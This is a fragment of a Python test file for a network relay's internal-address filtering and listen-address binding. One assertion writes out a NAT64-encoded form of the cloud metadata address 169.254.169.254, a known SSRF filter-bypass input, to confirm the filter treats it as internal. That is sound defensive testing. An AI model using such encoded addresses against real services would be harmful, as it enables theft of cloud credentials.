    assert canonical("64:ff9b::10.0.0.1") == "10.0.0.1" and is_internal("64:ff9b::a9fe:a9fe") and not is_internal("64:ff9b::1.1.1.1")


# --- listen addresses ----------------------------------------------------------------------------------


def test_relay_listens_only_on_the_given_addresses(tmp_path):
    async def scenario():
        relay = Relay(dataclasses.replace(load_config(), mode="shield"), load_zones(), None)
        servers = await listen(relay, ("127.0.0.1",), 0)
        bound = [sock.getsockname()[0] for server in servers for sock in server.sockets]
        for server in servers:
            server.close()
        return bound

    assert asyncio.run(scenario()) == ["127.0.0.1"]


def test_relay_does_not_start_when_an_address_cannot_be_bound(tmp_path):
    """If one of the listed addresses cannot be bound the relay does not start; it does not silently listen on fewer or
    more places (203.0.113.1 is not this machine's address)."""
    async def scenario():
        relay = Relay(dataclasses.replace(load_config(), mode="shield"), load_zones(), None)
        await listen(relay, ("127.0.0.1", "203.0.113.1"), 0, wait_seconds=0.2)

    with pytest.raises(OSError):
        asyncio.run(scenario())
